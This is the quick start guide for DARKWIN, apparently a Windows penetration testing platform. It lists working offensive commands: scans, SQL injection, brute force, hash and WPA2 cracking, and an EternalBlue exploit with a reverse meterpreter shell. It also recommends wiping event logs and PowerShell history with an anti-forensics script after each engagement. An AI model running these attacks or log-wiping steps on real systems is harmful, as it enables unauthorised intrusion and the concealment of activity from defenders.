# DARKWIN Quick Start Guide

## 🚀 Getting Started with DARKWIN

Welcome to DARKWIN! This guide will help you get started with your penetration testing platform.

---

## First Boot Checklist

After installing DARKWIN, complete these essential setup steps:

### 1. Verify Installation

```powershell
# Check DARKWIN version
Get-Content "C:\DARKWIN\version.txt"

# Verify tool installation
.\scripts\installation\system_validator.ps1

# List all installed tools
.\config\tool_management\tools_manifest.json | ConvertFrom-Json | 
    ForEach-Object { $_.categories.PSObject.Properties | ForEach-Object { $_.Value.tools | Select-Object name, version } }
```

### 2. Initialize Credential Vault

```powershell
# Create your first credential entry
.\scripts\security\credential_vault.ps1 `
    -Action Store `
    -Category Network `
    -Name "TestLab_Router" `
    -Username "admin" `
    -Password (Read-Host -AsSecureString "Enter password") `
    -UseTPM
```

### 3. Apply Security Hardening

```powershell
# Apply recommended security baseline
.\scripts\security\hardening_engine.ps1 `
    -Profile Balanced `
    -ComplianceFramework CIS `
    -GenerateReport

# Review hardening report
Start-Process "C:\DARKWIN\Reports\Hardening_Report_*.html"
```

### 4. Configure Network Settings

```powershell
# Test connectivity
.\scripts\networking\network_orchestrator.ps1 -Action TestConnectivity

# Check network status
.\scripts\networking\network_orchestrator.ps1 -Action Status
```

---

## Essential Commands

### Information Gathering

```powershell
# Network discovery
nmap -sn 192.168.1.0/24

# Port scanning
nmap -sS -sV -O -p- 192.168.1.100

# Service enumeration
nmap -sC -sV 192.168.1.100

# DNS enumeration
nslookup target.com
dnsenum target.com
```

### Web Application Testing

```powershell
# Start Burp Suite
& "C:\Program Files\BurpSuiteCommunity\BurpSuiteCommunity.exe"

# Directory fuzzing
ffuf -u https://target.com/FUZZ -w C:\DARKWIN\Wordlists\common.txt

# SQL injection testing
sqlmap -u "https://target.com/page?id=1" --batch --dbs

# XSS scanning
xsstrike -u "https://target.com/search?q=test"
```

### Password Attacks

```powershell
# Hash cracking with Hashcat
hashcat -m 1000 -a 0 hashes.txt C:\DARKWIN\Wordlists\rockyou.txt

# Network login bruteforce
hydra -L users.txt -P passwords.txt 192.168.1.100 ssh

# Windows authentication
crackmapexec smb 192.168.1.0/24 -u administrator -p passwords.txt
```

### Exploitation

```powershell
# Start Metasploit
msfconsole

# Inside msfconsole:
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.1.100
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.50
exploit
```

### Wireless Testing

```powershell
# Monitor mode
airmon-ng start wlan0

# Capture handshake
airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon

# Crack WPA2
aircrack-ng -w rockyou.txt -b AA:BB:CC:DD:EE:FF capture-01.cap
```

---

## Daily Workflow

### Pre-Engagement

1. **Review Scope**
   - Confirm authorized targets
   - Document IP ranges and domains
   - Store credentials in vault

2. **Prepare Environment**
   ```powershell
   # Update tools
   .\scripts\maintenance\update_manager_advanced.ps1 -Mode Check
   
   # Setup VPN (if required)
   .\scripts\networking\network_orchestrator.ps1 `
       -Action SetupVPN `
       -VPNConfig "C:\DARKWIN\Config\vpn\client.ovpn"
   ```

3. **Create Workspace**
   ```powershell
   $engagementName = "Client_2024"
   New-Item -ItemType Directory -Path "C:\Engagements\$engagementName"
   Set-Location "C:\Engagements\$engagementName"
   ```

### During Engagement

1. **Information Gathering**
   ```powershell
   # OSINT
   theHarvester -d target.com -b all -f results
   
   # Subdomain enumeration
   amass enum -d target.com -o subdomains.txt
   
   # Port scanning
   nmap -sS -sV -oA nmap_scan target.com
   ```

2. **Vulnerability Assessment**
   ```powershell
   # Web scanning
   nikto -h https://target.com -o nikto_results.html
   
   # Automated scanning
   nuclei -u https://target.com -o nuclei_results.txt
   ```

3. **Exploitation**
   - Document all findings
   - Take screenshots
   - Save command output

4. **Documentation**
   - Keep detailed notes
   - Log all commands
   - Track discovered vulnerabilities

### Post-Engagement

1. **Evidence Collection**
   ```powershell
   # Gather screenshots
   Copy-Item "C:\Engagements\$engagementName\screenshots\*" `
       -Destination "C:\Evidence\$engagementName\"
   
   # Export credentials used
   .\scripts\security\credential_vault.ps1 `
       -Action Export `
       -ExportPath "C:\Evidence\$engagementName\credentials_backup.db.enc"
   ```

2. **Cleanup**
   ```powershell
   # Clean evidence from system
   .\scripts\security\anti_forensics\anti_forensics_toolkit.ps1 `
       -Mode Selective `
       -Targets @("EventLogs", "PowerShellHistory", "RecentDocs") `
       -SecureErase
   
   # Disconnect VPN
   .\scripts\networking\network_orchestrator.ps1 -Action Cleanup
   ```

3. **Report Generation**
   - Compile findings
   - Create executive summary
   - Provide remediation recommendations

---

## Common Tasks

### Updating Tools

```powershell
# Check for updates
.\scripts\maintenance\update_manager_advanced.ps1 -Mode Check

# Update all tools
.\scripts\maintenance\update_manager_advanced.ps1 -Mode Update -AutoApprove

# Generate update report
.\scripts\maintenance\update_manager_advanced.ps1 -Mode Report
```

### Managing Credentials

```powershell
# Store new credential
.\scripts\security\credential_vault.ps1 `
    -Action Store `
    -Category SSH `
    -Name "Production_Server" `
    -Username "root" `
    -Password (ConvertTo-SecureString "P@ssw0rd" -AsPlainText -Force) `
    -Metadata @{IP="10.0.0.50"; Port=22}

# Retrieve credential
.\scripts\security\credential_vault.ps1 `
    -Action Retrieve `
    -Category SSH `
    -Name "Production_Server"

# List all credentials
.\scripts\security\credential_vault.ps1 -Action List
```

### Network Configuration

```powershell
# Setup TOR
.\scripts\networking\network_orchestrator.ps1 -Action EnableTOR

# Configure proxy chain
.\scripts\networking\network_orchestrator.ps1 `
    -Action ConfigureProxy `
    -ProxyChain @("socks5://127.0.0.1:9050", "http://proxy.example.com:8080")

# Test connectivity
.\scripts\networking\network_orchestrator.ps1 -Action TestConnectivity
```

---

## Troubleshooting

### Tool Not Working

```powershell
# Verify installation
Get-Command <tool-name>

# Check PATH
$env:Path

# Reinstall tool
.\scripts\installation\tool_orchestrator.ps1 -ToolName "<tool-name>"
```

### Network Issues

```powershell
# Reset network stack
netsh winsock reset
netsh int ip reset
ipconfig /flushdns

# Check firewall
Get-NetFirewallProfile
Get-NetFirewallRule | Where-Object { $_.Enabled -eq $true }
```

### Credential Vault Errors

```powershell
# Check vault status
Test-Path "C:\DARKWIN\Secure\CredentialVault\vault.db.enc"

# Re-initialize vault
.\scripts\security\credential_vault.ps1 -Action Initialize
```

---

## Best Practices

### Security
- ✅ Always obtain proper authorization before testing
- ✅ Use VPN for remote engagements
- ✅ Enable anti-forensics after each engagement
- ✅ Keep credentials in encrypted vault
- ✅ Regular security updates

### Organization
- ✅ Create separate workspace for each engagement
- ✅ Use consistent naming conventions
- ✅ Document all findings immediately
- ✅ Maintain engagement timeline
- ✅ Archive completed engagements

### Legal
- ✅ Sign engagement agreements
- ✅ Define clear scope
- ✅ Maintain chain of custody for evidence
- ✅ Follow responsible disclosure
- ✅ Comply with all applicable laws

---

## Next Steps

1. **Read Full Documentation**
   - [README.md](../README.md) - Platform overview
   - [SETUP.md](../SETUP.md) - Installation guide
   - [Tool Usage Guides](./tool_usage_guides/) - Individual tool tutorials

2. **Practice in Lab**
   - Set up vulnerable targets
   - Practice common attack techniques
   - Familiarize yourself with tools

3. **Stay Updated**
   - Join DARKWIN community
   - Follow security news
   - Update tools regularly

4. **Get Certified**
   - OSCP (Offensive Security Certified Professional)
   - CEH (Certified Ethical Hacker)
   - PNPT (Practical Network Penetration Tester)

---

**Need Help?**
- 📚 Documentation: `C:\DARKWIN\documentation\`
- 💬 Community: https://discord.gg/darkwin
- 🐛 Issues: https://github.com/darkwin/darkwin-os/issues
- ✉️ Support: viphacker.100.org@gmail.com

---

**Happy Hacking! 🛡️**
